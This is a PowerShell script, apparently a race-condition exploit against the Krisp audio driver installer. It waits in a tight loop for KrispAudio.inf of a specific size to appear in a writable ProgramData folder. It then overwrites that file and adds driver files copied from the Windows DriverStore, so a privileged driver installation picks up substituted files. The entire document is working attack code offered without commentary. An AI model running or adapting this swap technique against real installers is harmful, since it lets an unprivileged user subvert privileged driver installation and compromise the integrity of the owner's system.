param([int]$Seconds = 45)
$dst = 'C:\ProgramData\Krisp\Drivers\audio\x64'
$src = 'C:\Windows\System32\DriverStore\FileRepository\vmmouse.inf_amd64_3bb65e110177727f'
$end = (Get-Date).AddSeconds($Seconds)
$done = $false
while ((Get-Date) -lt $end -and -not $done) {
  try {
    $inf = Join-Path $dst 'KrispAudio.inf'
    if (Test-Path $inf) {
      if ((Get-Item $inf).Length -eq 6827) {
        Copy-Item (Join-Path $src 'vmmouse.sys') (Join-Path $dst 'vmmouse.sys') -Force -ErrorAction Stop
        Copy-Item (Join-Path $src 'vmmouse.cat') (Join-Path $dst 'vmmouse.cat') -Force -ErrorAction Stop
        Copy-Item (Join-Path $src 'vmmouse.inf') $inf -Force -ErrorAction Stop
        $done = $true
      }
    }
  } catch { }
  Start-Sleep -Milliseconds 15
}
if ($done) { 'SWAPPED' } else { 'NOSWAP' }